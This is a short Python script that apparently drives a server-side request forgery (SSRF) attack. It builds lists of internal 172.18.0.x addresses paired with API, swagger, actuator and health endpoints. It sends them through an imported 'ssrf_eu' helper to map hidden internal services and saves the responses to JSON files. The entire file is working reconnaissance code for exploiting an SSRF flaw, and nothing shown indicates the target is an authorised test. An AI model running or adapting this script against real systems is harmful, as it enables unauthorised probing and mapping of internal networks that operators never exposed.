import sys,json
sys.path.insert(0,'/root/i85414')
import ssrf_eu as S
stage=sys.argv[1]
if stage=="api":
    t={}; i=0
    for ip in ["172.18.0.3","172.18.0.4","172.18.0.5","172.18.0.1"]:
        for p in ["/api/v1/configs/client","/api/v1/ping","/api/v1/user","/api/v1/system/info","/help/apidog.html"]:
            i+=1; t["a%02d"%i]="http://%s%s"%(ip,p)
    out=S.run(t,4)
elif stage=="get2":
    paths=["/nginx_status","/api","/v1","/swagger","/openapi.json","/actuator/health","/actuator","/healthz","/readyz","/livez","/internal/health","/internal/status"]
    t={}; i=0
    for ip in ["172.18.0.3","172.18.0.4","172.18.0.5"]:
        for p in paths:
            i+=1; t["x%03d"%i]="http://%s%s"%(ip,p)
    out=S.run(t,5)
json.dump(out,open("/root/i85414/ssrf_s4_%s.json"%stage,"w"),indent=1); print("SAVED",stage,len(out))
